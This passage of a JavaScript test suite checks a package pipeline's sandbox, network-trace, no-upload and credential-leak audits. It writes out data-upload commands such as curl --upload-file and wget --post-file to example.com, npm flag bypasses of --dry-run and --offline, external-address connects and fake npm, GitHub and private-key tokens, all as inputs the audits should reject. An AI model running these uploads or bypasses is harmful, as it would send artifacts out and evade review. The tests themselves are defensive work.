        researchOnly: true,
        rightsDecision: 'APPROVED_FOR_PUBLIC_NPM',
        rightsEvidenceIds: ['trust4-npm-rights-review-2026-12-03'],
      },
      {
        componentRights: [
          { component: 'imgt-derived-vdj', status: 'APPROVED_FOR_PUBLIC_NPM' },
          { component: 'mouse-c', status: 'APPROVED_FOR_PUBLIC_NPM' },
        ],
        id: 'mouse-bcr@1',
        researchOnly: true,
        rightsDecision: 'APPROVED_FOR_PUBLIC_NPM',
        rightsEvidenceIds: ['trust4-npm-rights-review-2026-12-03'],
      },
    ],
    publication: { researchOnly: true, status: PUBLICATION_STATUS },
    schema: 'cdr3po.reference-manifest/1',
  };
}

function writeTarGzip(destination, packageRoot, relativePaths, overrides = {}) {
  const entries = [];
  for (const relative of [...relativePaths].sort()) {
    const value = Object.hasOwn(overrides, relative)
      ? overrides[relative]
      : fs.readFileSync(path.join(packageRoot, relative));
    const bytes = Buffer.isBuffer(value) ? value : Buffer.from(value);
    entries.push(tarHeader(`package/${relative}`, bytes.length), bytes, Buffer.alloc(padding(bytes.length)));
  }
  const tar = Buffer.concat([...entries.flat(), Buffer.alloc(1024)]);
  fs.writeFileSync(destination, zlib.gzipSync(tar, { level: 9, mtime: 0 }));
}

function tarHeader(name, size) {
  const header = Buffer.alloc(512);
  writeTarString(header, 0, 100, name);
  writeTarOctal(header, 100, 8, 0o644);
  writeTarOctal(header, 108, 8, 0);
  writeTarOctal(header, 116, 8, 0);
  writeTarOctal(header, 124, 12, size);
  writeTarOctal(header, 136, 12, 0);
  header.fill(0x20, 148, 156);
  header[156] = '0'.charCodeAt(0);
  writeTarString(header, 257, 6, 'ustar');
  writeTarString(header, 263, 2, '00');
  const checksum = header.reduce((total, byte) => total + byte, 0);
  writeTarOctal(header, 148, 8, checksum);
  return header;
}

function writeTarString(buffer, offset, length, value) {
  const bytes = Buffer.from(value);
  assert.ok(bytes.length <= length, `tar value too long: ${value}`);
  bytes.copy(buffer, offset);
}

test('network trace audit catches absolute-path, spoofed-argv0, flag-inserted, bun/npm/upload execs, and execveat/C-escapes', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-network-exec-'));
  try {
    const prefix = path.join(root, 'trace');
    const writeLauncher = () => fs.writeFileSync(
      `${prefix}.100`,
      'execve("/usr/bin/bwrap", ["bwrap"], 0x0) = 0\nclone(child_stack=NULL, flags=SIGCHLD) = 101\n',
    );
    writeLauncher();

    const prohibitedLines = [
      'execve("/usr/bin/git", ["/usr/bin/git", "push"], 0x0) = 0',
      'execve("/usr/bin/git", ["git", "-C", "/tmp/repo", "push"], 0x0) = 0',
      'execve("/usr/bin/git", ["innocent", "push"], 0x0) = 0',
      'execve("/usr/bin/rsync", ["/usr/bin/rsync", "-a", "a", "b"], 0x0) = 0',
      'execve("/usr/bin/bun", ["/usr/bin/bun", "publish"], 0x0) = 0',
      'execve("/usr/bin/bun", ["bun", "--cwd", "/tmp", "pm", "pack"], 0x0) = 0',
      'execve("/usr/bin/npm", ["npm", "--registry", "https://example.com", "publish"], 0x0) = 0',
      'execve("/usr/bin/npm", ["npm", "--prefix", "/tmp", "pack"], 0x0) = 0',
      'execve("/usr/bin/curl", ["/usr/bin/curl", "--upload-file", "x.tgz", "https://example.com"], 0x0) = 0',
      'execve("/usr/bin/wget", ["/usr/bin/wget", "--post-file=x.tgz", "https://example.com"], 0x0) = 0',
      'execveat(AT_FDCWD, "/usr/bin/git", ["git", "push"], 0x0, 0) = 0',
    ];
    for (const line of prohibitedLines) {
      fs.writeFileSync(`${prefix}.101`, `${line}\n`);
      assert.throws(() => auditNetworkTrace(prefix), /runtime process audit found 1 violation/, line);
    }

    // Paths containing '[' and strace C escapes (\xNN, octal, \a, \v) parse cleanly.
    fs.writeFileSync(
      `${prefix}.101`,
      [
        'execve("/tmp/dir[1]/tool", ["tool", "a\\x1b\\377\\a\\v\\"\\\\"], 0x0) = 0',
        'execveat(AT_FDCWD, "/bin/true", ["true", "ok"], 0x0, 0) = 0',
        'execve("/usr/bin/npm", ["npm", "pack", "--dry-run"], 0x0) = 0',
      ].join('\n'),
    );
    const parsed = auditNetworkTrace(prefix);
    assert.equal(parsed.runtimeExecCount, 3);
    assert.equal(parsed.executedArgv[0][0], 'tool');
    assert.equal(parsed.executedArgv[0][1].includes('\x1b'), true);
    assert.equal(parsed.executedArgv[0][1].includes('\x07'), true);
    assert.equal(parsed.executedArgv[0][1].includes('\x0b'), true);
    assert.deepEqual(parsed.executedArgv[1], ['true', 'ok']);

    // Redacted execveat parses cleanly when expectedExecutableCounts is active.
    fs.writeFileSync(
      `${prefix}.101`,
      'execveat(AT_FDCWD, "/run/cdr3po-pinned/node", [...], 0x0, 0) = 0\n',
    );
    const redacted = auditNetworkTrace(prefix, {
      expectedExecutableCounts: { '/run/cdr3po-pinned/node': 1 },
    });
    assert.deepEqual(redacted.executedArgv, [['/run/cdr3po-pinned/node']]);

    // Shared no-upload command audit also catches leading flags, bun publish, and bun pm pack.
    for (const argv of [
      ['/usr/bin/bun', 'publish'],
      ['/usr/bin/bun', '--cwd', '/tmp', 'pm', 'pack'],
      ['/usr/bin/npm', '--registry', 'https://example.com', 'publish'],
      ['/usr/bin/git', '-C', '/tmp/repo', 'push'],
      ['/usr/bin/curl', '-T', 'candidate.tgz', 'https://example.com'],
      ['/usr/bin/wget', '--body-file', 'candidate.tgz', 'https://example.com'],
    ]) {
      assert.throws(
        () => auditNoUpload({
          commands: [{ argv, cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
          schema: 'cdr3po.distribution-command-manifest/1',
        }),
        /no-upload audit found 1 violation/,
      );
    }
    assert.equal(
      auditNoUpload({
        commands: [{ argv: ['/usr/bin/npm', 'pack', '--dry-run'], cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
        schema: 'cdr3po.distribution-command-manifest/1',
      }).status,
      'passed',
    );

    // Bubblewrap args do not hardcode developer home directory.
    const tracePrefix = createNetworkTracePrefix(root);
    try {
      const plan = networkConfinementCommand('/bin/true', [], { tracePrefix });
      assert.equal(plan.args.includes('/home/xzx'), false);
    } finally {
      removeNetworkTraceFiles(tracePrefix);
    }
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('network trace monitored file reads catch O_RDWR, openat2, and relative/dirfd opens', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-network-open-'));
  const referencePath = path.join(root, 'installed/references/human-bcr@1.fa.gz');
  const monitoredFileReads = [{ id: 'references/human-bcr@1.fa.gz', path: referencePath }];
  try {
    const prefix = path.join(root, 'trace');
    fs.writeFileSync(
      `${prefix}.100`,
      'execve("/usr/bin/bwrap", ["bwrap"], 0x0) = 0\nclone(child_stack=NULL, flags=SIGCHLD) = 101\n',
    );

    const countedLines = [
      `openat(AT_FDCWD, ${JSON.stringify(referencePath)}, O_RDWR|O_CLOEXEC) = 3`,
      `openat2(AT_FDCWD, ${JSON.stringify(referencePath)}, {flags=O_RDWR|O_CLOEXEC, mode=0, resolve=0}, 24) = 3`,
      'openat(AT_FDCWD, "./references/human-bcr@1.fa.gz", O_RDONLY|O_CLOEXEC) = 3',
      'openat(5, "human-bcr@1.fa.gz", O_RDONLY) = 6',
    ];
    for (const openLine of countedLines) {
      fs.writeFileSync(`${prefix}.101`, `execve("/bin/true", ["true"], 0x0) = 0\n${openLine}\n`);
      const audit = auditNetworkTrace(prefix, { monitoredFileReads });
      assert.equal(audit.monitoredFileReads.total, 1, openLine);
    }

    const uncountedLines = [
      `openat(AT_FDCWD, ${JSON.stringify(referencePath)}, O_WRONLY|O_CREAT) = 3`,
      `openat2(AT_FDCWD, ${JSON.stringify(referencePath)}, {flags=O_WRONLY|O_CLOEXEC, mode=0, resolve=0}, 24) = 3`,
      'openat(5</other/dir>, "human-bcr@1.fa.gz", O_RDONLY) = 6',
    ];
    for (const openLine of uncountedLines) {
      fs.writeFileSync(`${prefix}.101`, `execve("/bin/true", ["true"], 0x0) = 0\n${openLine}\n`);
      const audit = auditNetworkTrace(prefix, { monitoredFileReads });
      assert.equal(audit.monitoredFileReads.total, 0, openLine);
    }
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('runDistributionQualification rejects unknown dependencies and any dependency override outside test mode', async () => {
  await assert.rejects(
    () => qualifyDistribution({}, { unknownHook: () => {} }),
    /unsupported distribution qualification dependency override: unknownHook/,
  );

  const env = { ...process.env };
  delete env.NODE_TEST_CONTEXT;
  const script = [
    "import { runDistributionQualification } from './qualification/distribution/qualify.mjs';",
    'for (const dep of [{ verifyPublishedEvidence: () => {} }, { auditGeneratedEvidence: () => {} }, { now: () => new Date() }]) {',
    '  let failed = false;',
    '  try { await runDistributionQualification({}, dep); } catch (error) {',
    '    if (!/dependency overrides are test-only/.test(String(error))) throw error;',
    '    failed = true;',
    '  }',
    '  if (!failed) throw new Error("expected dependency override rejection");',
    '}',
  ].join('\n');
  const child = spawnSync(process.execPath, ['--input-type=module', '-e', script], {
    cwd: process.cwd(),
    env,
    encoding: 'utf8',
  });
  assert.equal(child.status, 0, child.stderr || child.stdout);
});

test('evidence inventory and generated leak audit use deterministic locale-independent sorting and no-follow reads', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-locale-sort-'));
  const symlinkRoot = `${root}-symlink`;
  try {
    fs.mkdirSync(path.join(root, 'audits'), { recursive: true });
    fs.writeFileSync(path.join(root, 'SUMMARY.md'), 'summary\n');
    fs.writeFileSync(path.join(root, 'audits/a.json'), '{}\n');
    fs.writeFileSync(path.join(root, 'z.txt'), 'z\n');

    const inventory = buildEvidenceInventory(root);
    assert.deepEqual(
      inventory.files.map((entry) => entry.path),
      ['SUMMARY.md', 'audits/a.json', 'z.txt'],
    );
    const leakAudit = auditGeneratedEvidence({ root });
    assert.equal(leakAudit.aggregateSha256, inventory.aggregateSha256);

    fs.symlinkSync(root, symlinkRoot, 'dir');
    assert.throws(() => buildEvidenceInventory(symlinkRoot), /ELOOP|ENOTDIR|symbolic link/u);
    assert.throws(
      () => verifyInstalledInventory(symlinkRoot, { candidate: {}, inventory: { paths: [] } }),
      /must not be a symlink/,
    );
  } finally {
    fs.rmSync(symlinkRoot, { force: true });
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('auditCandidateLeaks rejects unapproved .fa.gz nested archives and symlinked candidate tarballs', () => {
  const fixture = createFinalCandidateFixture();
  const symlinkTar = path.join(fixture.root, 'candidate-link.tgz');
  try {
    const extraGzip = { ...fixture.packageFiles, 'queries.fa.gz': zlib.gzipSync(Buffer.from('>q1\nACGT\n')) };
    writeTarGzip(fixture.candidatePath, fixture.packageRoot, Object.keys(extraGzip), extraGzip);
    assert.throws(
      () => auditCandidateLeaks({ candidatePath: fixture.candidatePath }),
      /candidate leak audit found 1 prohibited match/,
    );

    fs.symlinkSync(fixture.candidatePath, symlinkTar);
    assert.throws(
      () => auditCandidateLeaks({ candidatePath: symlinkTar }),
      /ELOOP|symbolic link/u,
    );
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('parseBunConsumerLock handles trailing commas followed by line or block comments', () => {
  const parsed = parseBunConsumerLock([
    '{',
    '  "a": 1, // trailing line comment',
    '  "b": [',
    '    "x, // comma inside string",',
    '    2, /* trailing block comment */',
    '  ], // trailing array comment',
    '}',
  ].join('\n'));
  assert.deepEqual(parsed, { a: 1, b: ['x, // comma inside string', 2] });
});

test('auditNetworkTrace rejects npm pack by default and allows it only with allowNpmPack while still rejecting npm publish', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-allow-npm-pack-'));
  try {
    const packPrefix = path.join(root, 'pack');
    fs.writeFileSync(`${packPrefix}.100`, [
      'execve("/usr/bin/bwrap", ["/usr/bin/bwrap", "--", "/run/cdr3po-pinned/pack/bin/node"], 0x0) = 0',
      'clone(child_stack=NULL, flags=CLONE_CHILD_CLEARTID) = 101',
    ].join('\n'));
    fs.writeFileSync(`${packPrefix}.101`, [
      'execve("/run/cdr3po-pinned/pack/bin/node", ["/run/cdr3po-pinned/pack/bin/node", "/run/cdr3po-pinned/pack/npm-cli.js", "pack", "--json"], 0x0) = 0',
    ].join('\n'));
    assert.throws(
      () => auditNetworkTrace(packPrefix),
      /runtime process audit found 1 violation/,
    );
    const allowed = auditNetworkTrace(packPrefix, { allowNpmPack: true });
    assert.equal(allowed.status, 'passed');

    const publishPrefix = path.join(root, 'publish');
    fs.writeFileSync(`${publishPrefix}.200`, [
      'execve("/usr/bin/bwrap", ["/usr/bin/bwrap", "--", "/run/cdr3po-pinned/pack/bin/node"], 0x0) = 0',
      'clone(child_stack=NULL, flags=CLONE_CHILD_CLEARTID) = 201',
    ].join('\n'));
    fs.writeFileSync(`${publishPrefix}.201`, [
      'execve("/run/cdr3po-pinned/pack/bin/node", ["/run/cdr3po-pinned/pack/bin/node", "/run/cdr3po-pinned/pack/npm-cli.js", "publish"], 0x0) = 0',
    ].join('\n'));
    assert.throws(
      () => auditNetworkTrace(publishPrefix, { allowNpmPack: true }),
      /runtime process audit found 1 violation/,
    );
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('C1/C2: auditNetworkTrace catches strace 6.19 IPv6, unparseable inet addresses, non-loopback IPv4-mapped IPv6, and EINPROGRESS connects', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-net-c1-c2-'));
  try {
    const prefix = path.join(root, 'trace');
    fs.writeFileSync(
      `${prefix}.100`,
      'execve("/usr/bin/bwrap", ["bwrap"], 0x0) = 0\nclone(child_stack=NULL, flags=SIGCHLD) = 101\n',
    );

    // strace 6.19 IPv6 bind("::") is ignored as unspecified; loopback ::1 and valid ::ffff:127.0.0.1 pass.
    fs.writeFileSync(
      `${prefix}.101`,
      [
        'execve("/bin/true", ["true"], 0x0) = 0',
        'bind(24, {sa_family=AF_INET6, sin6_port=htons(0), sin6_flowinfo=htonl(0), inet_pton(AF_INET6, "::", &sin6_addr), sin6_scope_id=0}, 28) = 0',
        'connect(25, {sa_family=AF_INET6, sin6_port=htons(443), sin6_flowinfo=htonl(0), inet_pton(AF_INET6, "::1", &sin6_addr), sin6_scope_id=0}, 28) = -1 EINPROGRESS (Operation now in progress)',
        'connect(26, {sa_family=AF_INET6, sin6_port=htons(443), sin6_flowinfo=htonl(0), inet_pton(AF_INET6, "::ffff:127.0.0.1", &sin6_addr), sin6_scope_id=0}, 28) = 0',
      ].join('\n'),
    );
    const loopbackAudit = auditNetworkTrace(prefix);
    assert.equal(loopbackAudit.status, 'passed');
    assert.equal(loopbackAudit.internetSocketCount, 2);

    // Real strace 6.19 external IPv6, malformed IPv4-mapped IPv6, unparseable address-bearing syscalls, and EINPROGRESS connects all fail.
    const failingLines = [
      'connect(23, {sa_family=AF_INET6, sin6_port=htons(443), sin6_flowinfo=htonl(0), inet_pton(AF_INET6, "2606:4700:4700::1111", &sin6_addr), sin6_scope_id=0}, 28) = 0',
      'connect(23, {sa_family=AF_INET6, sin6_port=htons(443), sin6_flowinfo=htonl(0), inet_pton(AF_INET6, "::ffff:127.evil", &sin6_addr), sin6_scope_id=0}, 28) = 0',
      'connect(23, {sa_family=AF_INET6, sin6_port=htons(443), sin6_flowinfo=htonl(0), sin6_scope_id=0}, 28) = 0',
      'sendto(23, "hi", 2, 0, {sa_family=AF_INET, sin_port=htons(53)}, 16) = 2',
      'sendmsg(23, {msg_name={sa_family=AF_INET6, sin6_port=htons(53)}, msg_namelen=28}, 0) = 2',
      'connect(24, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("203.0.113.7")}, 16) = -1 EINPROGRESS (Operation now in progress)',
      'connect(24, {sa_family=AF_INET6, sin6_port=htons(443), sin6_flowinfo=htonl(0), inet_pton(AF_INET6, "2606:4700:4700::1111", &sin6_addr), sin6_scope_id=0}, 28) = -1 EINPROGRESS (Operation now in progress)',
      'connect(24, {sa_family=AF_UNIX, sun_path="/host/socket"}, 110) = -1 EINPROGRESS (Operation now in progress)',
    ];
    for (const syscallLine of failingLines) {
      fs.writeFileSync(`${prefix}.101`, `execve("/bin/true", ["true"], 0x0) = 0\n${syscallLine}\n`);
      assert.throws(() => auditNetworkTrace(prefix), /runtime network audit found 1 violation/, syscallLine);
    }

    // Live strace 6.19 integration test: capture real IPv6 bind/connect(=-1 EINPROGRESS) output.
    const work = path.join(root, 'work');
    fs.mkdirSync(work);
    const livePrefix = createNetworkTracePrefix(root);
    const envRoot = path.resolve('.pixi/envs/default');
    try {
      const { confined, result } = runNetworkConfinement(
        path.join(envRoot, 'bin/node'),
        [
          '-e',
          'const net = require("node:net"); const s = net.createServer(); s.listen(0, "::1", () => { const c = net.connect(s.address().port, "::1", () => { c.end(); s.close(); }); });',
        ],
        {
          tracePrefix: livePrefix,
          readablePaths: [envRoot],
          writablePaths: [work],
          cwd: work,
          env: { LC_ALL: 'C', TZ: 'UTC' },
          timeout: 30_000,
        },
      );
      assert.equal(result.status, 0, result.stderr.toString('utf8'));
      const liveAudit = auditNetworkTrace(livePrefix, { bubblewrapExec: confined.bubblewrapExec });
      assert.equal(liveAudit.status, 'passed');
      assert.ok(liveAudit.families.includes('AF_INET6'));
      assert.ok(liveAudit.internetSocketCount >= 2);

      // Rewriting the captured live strace 6.19 IPv6 loopback address to an external IPv6 fails audit.
      const traceDir = path.dirname(livePrefix);
      let rewroteConnect = false;
      for (const name of fs.readdirSync(traceDir)) {
        const file = path.join(traceDir, name);
        const text = fs.readFileSync(file, 'utf8');
        if (text.includes('connect(') && text.includes('inet_pton(AF_INET6, "::1", &sin6_addr)')) {
          fs.writeFileSync(
            file,
            text.replace(
              /(connect\([^\n]*inet_pton\(AF_INET6, )"::1"(, &sin6_addr\))/u,
              '$1"2606:4700:4700::1111"$2',
            ),
          );
          rewroteConnect = true;
        }
      }
      assert.equal(rewroteConnect, true, 'expected live strace 6.19 IPv6 connect line');
      assert.throws(
        () => auditNetworkTrace(livePrefix, { bubblewrapExec: confined.bubblewrapExec }),
        /runtime network audit found 1 violation/,
      );
    } finally {
      removeNetworkTraceFiles(livePrefix);
    }
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('C3: network confinement and controlled-storage helpers handle ..-prefixed paths and reject symlink escapes', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-c3-boundaries-'));
  const outside = fs.mkdtempSync(path.join(tmpdir(), 'cdr3po-c3-outside-'));
  try {
    // isOutsidePath handles ..-prefixed sibling/descendant names accurately.
    assert.equal(isOutsidePath('..'), true);
    assert.equal(isOutsidePath(`..${path.sep}escape`), true);
    assert.equal(isOutsidePath('/abs/path'), true);
    assert.equal(isOutsidePath('..trace'), false);
    assert.equal(isOutsidePath(`..trace${path.sep}trace`), false);

    // portableIdentity allows legitimate ..-prefixed descendant inside sourceRoot.
    const dotdotChild = path.join(root, '..artifact', 'file.json');
    const relocated = portableIdentity({ path: dotdotChild, bytes: 1, sha256: '0'.repeat(64) }, path.join(root, 'out'), root);
    assert.equal(relocated.path, path.join(root, 'out', '..artifact', 'file.json'));

    // ..-prefixed trace directory INSIDE writable confinement dir is rejected.
    const writable = path.join(root, 'work');
    const dotdotTraceDir = path.join(writable, '..trace');
    fs.mkdirSync(dotdotTraceDir, { recursive: true });
    assert.throws(
      () => networkConfinementCommand('/bin/true', [], {
        tracePrefix: path.join(dotdotTraceDir, 'trace'),
        writablePaths: [writable],
      }),
      /network trace must be outside writable confinement paths/,
    );

    // Symlinked writablePaths pointing to traceDirectory is rejected.
    const tracePrefix = createNetworkTracePrefix(root);
    const traceDir = path.dirname(tracePrefix);
    const symlinkWritable = path.join(root, 'writable-alias');
    fs.symlinkSync(traceDir, symlinkWritable, 'dir');
    try {
      assert.throws(
        () => networkConfinementCommand('/bin/true', [], {
          tracePrefix,
          writablePaths: [symlinkWritable],
        }),
        /must not contain symbolic links/,
      );
      // Writable subdirectory inside traceDirectory is rejected (disjointness).
      const nestedWritable = path.join(traceDir, 'nested');
      fs.mkdirSync(nestedWritable);
      assert.throws(
        () => networkConfinementCommand('/bin/true', [], {
          tracePrefix,
          writablePaths: [nestedWritable],
        }),
        /network trace must be outside writable confinement paths/,
      );
    } finally {
      removeNetworkTraceFiles(tracePrefix);
    }

    // createNetworkTracePrefix rejects symlinked controlled root BEFORE creating directories outside controlled storage.
    const symlinkControlled = path.join(root, 'symlink-controlled');
    fs.symlinkSync(outside, symlinkControlled, 'dir');
    assert.throws(
      () => createNetworkTracePrefix(path.join(symlinkControlled, 'nested')),
      /must not contain symbolic links/,
    );
    assert.equal(fs.existsSync(path.join(outside, 'nested')), false);

    // retainNetworkTraceFiles rejects symlinked destination BEFORE creating directories/files outside controlled storage.
    const realTracePrefix = createNetworkTracePrefix(root);
    try {
      fs.writeFileSync(`${realTracePrefix}.100`, 'execve("/usr/bin/bwrap", ["bwrap"], 0x0) = 0\n');
      assert.throws(
        () => retainNetworkTraceFiles(realTracePrefix, path.join(symlinkControlled, 'retained')),
        /must not contain symbolic links/,
      );
      assert.equal(fs.existsSync(path.join(outside, 'retained')), false);

      // Symlinked trace source file is rejected by openRegularFilePath.
      const symlinkSourcePrefix = path.join(root, 'sym-src-trace');
      fs.symlinkSync(`${realTracePrefix}.100`, `${symlinkSourcePrefix}.100`);
      assert.throws(
        () => retainNetworkTraceFiles(symlinkSourcePrefix, path.join(root, 'retained-from-symlink')),
        /ELOOP|symbolic link/u,
      );
    } finally {
      removeNetworkTraceFiles(realTracePrefix);
    }
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
    fs.rmSync(outside, { recursive: true, force: true });
  }
});

test('H1: prohibited command and no-upload audits resist Node flags before npm-cli.js and --dry-run/--offline bypasses', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-h1-argv-'));
  try {
    // Node CLI flags (including value-taking flags and --) before npm-cli.js normalize to ['npm', ...].
    assert.deepEqual(
      effectiveCommandArgv(['/pinned/node', '--no-warnings', '/pinned/npm-cli.js', 'publish']),
      ['npm', 'publish'],
    );
    assert.deepEqual(
      effectiveCommandArgv(['/pinned/node', '-r', 'dotenv/config', '--import', './hook.mjs', '-C', 'dev', '--loader', './l.mjs', '--env-file', '.env', '--', '/pinned/npm-cli.js', 'pack']),
      ['npm', 'pack'],
    );
    assert.deepEqual(
      effectiveCommandArgv(['/pinned/node', '-e', 'console.log(1)', 'npm-cli.js', 'publish']),
      ['node', '-e', 'console.log(1)', 'npm-cli.js', 'publish'],
    );

    for (const argv of [
      ['/pinned/node', '--no-warnings', '/pinned/npm-cli.js', 'publish'],
      ['/pinned/node', '--max-old-space-size=4096', '/pinned/npm-cli.js', 'pack'],
      ['/pinned/node', '-r', 'preload.cjs', '/pinned/npm-cli.js', 'publish'],
      ['/pinned/node', '--', '/pinned/npm-cli.js', 'publish'],
      ['/usr/bin/npm', 'pack', '--dry-run', '--dry-run=false'],
      ['/usr/bin/npm', 'pack', '--dry-run', '--no-dry-run'],
      ['/usr/bin/npm', 'pack', '--', '--dry-run'],
      ['/usr/bin/npm', 'pack', '--prefix', '--dry-run'],
    ]) {
      assert.ok(matchProhibitedCommandArgv(argv).length > 0, `expected prohibited: ${argv.join(' ')}`);
      assert.throws(
        () => auditNoUpload({
          commands: [{ argv, cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
          schema: 'cdr3po.distribution-command-manifest/1',
        }),
        /no-upload audit found 1 violation/,
        argv.join(' '),
      );
    }

    // Legitimate --dry-run overrides earlier --dry-run=false.
    assert.deepEqual(matchProhibitedCommandArgv(['/usr/bin/npm', 'pack', '--dry-run=false', '--dry-run']), []);

    // --offline bypasses in auditNoUpload are rejected.
    for (const argv of [
      ['/usr/bin/npm', 'install', '--offline', '--online'],
      ['/usr/bin/npm', 'install', '--offline', '--no-offline'],
      ['/usr/bin/npm', 'install', '--offline', '--offline=false'],
      ['/usr/bin/npm', 'install', '--', '--offline'],
      ['/usr/bin/npm', 'install', '--prefix', '--offline'],
      ['/usr/bin/npx', 'some-pkg', '--offline'],
      ['/usr/bin/npx', 'some-pkg', '--', '--offline'],
      ['/usr/bin/bunx', 'some-pkg', '--offline'],
      ['/usr/bin/bun', 'install', '--offline', '--online'],
    ]) {
      assert.throws(
        () => auditNoUpload({
          commands: [{ argv, cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
          schema: 'cdr3po.distribution-command-manifest/1',
        }),
        /no-upload audit found 1 violation/,
        argv.join(' '),
      );
    }
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('H2: leak audits scan >64 KiB traces, logs, docs, and non-UTF-8 non-NUL files for credentials without crashing', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-h2-creds-'));
  try {
    const paddingText = 'ordinary distribution audit line\n'.repeat(2500);

    // >64 KiB trace.101 with npm token is caught.
    const traceRoot = path.join(root, 'trace-evidence');
    fs.mkdirSync(traceRoot);
    fs.writeFileSync(
      path.join(traceRoot, 'trace.101'),
      `${paddingText}\nnpm_123456789012345678901234567890\n`,
    );
    assert.throws(
      () => auditGeneratedEvidence({ root: traceRoot }),
      /generated evidence leak audit found 1 prohibited match/,
    );

    // >64 KiB .log file with private key header is caught.
    const logRoot = path.join(root, 'log-evidence');
    fs.mkdirSync(logRoot);
    fs.writeFileSync(
      path.join(logRoot, 'npm-install.log'),
      `${paddingText}\n-----BEGIN PRIVATE KEY-----\n`,
    );
    assert.throws(
      () => auditGeneratedEvidence({ root: logRoot }),
      /generated evidence leak audit found 1 prohibited match/,
    );

    // >64 KiB non-UTF-8 non-NUL file does not crash and still catches ASCII credential patterns.
    const rawRoot = path.join(root, 'raw-evidence');
    fs.mkdirSync(rawRoot);
    const nonUtf8Clean = Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.alloc(70 * 1024, 0x41)]);
    fs.writeFileSync(path.join(rawRoot, 'opaque.dat'), nonUtf8Clean);
    assert.equal(auditGeneratedEvidence({ root: rawRoot }).status, 'passed');
    fs.writeFileSync(
      path.join(rawRoot, 'opaque.dat'),
      Buffer.concat([nonUtf8Clean, Buffer.from('\nghp_123456789012345678901234567890\n')]),
    );
    assert.throws(
      () => auditGeneratedEvidence({ root: rawRoot }),
      /generated evidence leak audit found 1 prohibited match/,
    );

    // >64 KiB NOTICE / .html / .svg in candidate tarball are scanned by auditCandidateLeaks.
    const fixture = createFinalCandidateFixture();
    try {
      const largeNotice = {
        ...fixture.packageFiles,
        'NOTICE': `${paddingText}\nnpm_123456789012345678901234567890\n`,
      };
      writeTarGzip(fixture.candidatePath, fixture.packageRoot, Object.keys(largeNotice), largeNotice);
      assert.throws(
        () => auditCandidateLeaks({ candidatePath: fixture.candidatePath }),
        /candidate leak audit found 1 prohibited match/,
      );
    } finally {
      removeFinalCandidateFixture(fixture.root);
    }
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('H3: validateTerminalEvidenceEnvelope cross-checks parsed completed-evidence.json and terminalLeakAudits', async () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-h3-envelope-'));
  try {
    const candidateSha256 = 'c'.repeat(64);
    const createdAt = '2026-12-01T12:00:00.000Z';
    const sidecarTargets = [
      'candidate-binding.json',
      'candidate-reattestations.json',
      'completed-evidence.json',
      'distribution-qualification-report.json',
      'evidence-inventory.json',
      'final-artifact-manifest.json',
      'freeze-record.json',
      'post-freeze-attestation.json',
      'pre-freeze-checks.json',
      'SUMMARY.md',
      'audits/generated-evidence-leak-audit-completed-evidence.json',
      'audits/generated-evidence-leak-audit-final.json',
      'audits/generated-evidence-leak-audit-manifest.json',
    ];
    const identity = (relative) => ({ path: path.join(root, relative), ...measurement(path.join(root, relative)) });
    const writeFixtureTree = ({ completedCandidateSha = candidateSha256, finalAuditStatus = 'passed', finalAuditMatches = [] } = {}) => {
      if (fs.existsSync(root)) makeTestTreeWritable(root);
      for (const relative of sidecarTargets) {
        if (relative === 'completed-evidence.json') continue;
        const file = path.join(root, relative);
        fs.mkdirSync(path.dirname(file), { recursive: true });
        if (relative.startsWith('audits/generated-evidence-leak-audit-')) {
          const isFinal = relative.endsWith('final.json');
          fs.writeFileSync(file, canonicalJson({
            schema: 'cdr3po.generated-evidence-leak-audit/1',
            status: isFinal ? finalAuditStatus : 'passed',
            root,
            filesScanned: 1,
            bytesScanned: 10,
            aggregateSha256: 'd'.repeat(64),
            controlledDigestIndex: null,
            excludedPaths: [],
            excludedFiles: [],
            rules: ['credential-pattern', 'controlled-exact-digest', 'controlled-chunk-digest'],
            matches: isFinal ? finalAuditMatches : [],
          }));
        } else {
          fs.writeFileSync(file, `${relative}\n`);
        }
      }
      const completed = buildCompletedEvidenceIdentity({
        root,
        candidateSha256: completedCandidateSha,
        createdAt,
        artifacts: {
          binding: identity('candidate-binding.json'),
          evidenceInventory: identity('evidence-inventory.json'),
          finalArtifactManifest: identity('final-artifact-manifest.json'),
          finalGeneratedEvidenceLeakAudit: identity('audits/generated-evidence-leak-audit-final.json'),
          finalManifestLeakAudit: identity('audits/generated-evidence-leak-audit-manifest.json'),
          freezeRecord: identity('freeze-record.json'),
          postFreezeAttestation: identity('post-freeze-attestation.json'),
          reattestations: identity('candidate-reattestations.json'),
          report: identity('distribution-qualification-report.json'),
          summary: identity('SUMMARY.md'),
        },
        verifyArtifacts: false,
      });
      fs.writeFileSync(path.join(root, 'completed-evidence.json'), canonicalJson(completed));
      for (const relative of sidecarTargets) {
        const file = path.join(root, relative);
        fs.writeFileSync(`${file}.sha256`, `${measurement(file).sha256}  ${path.basename(file)}\n`);
      }
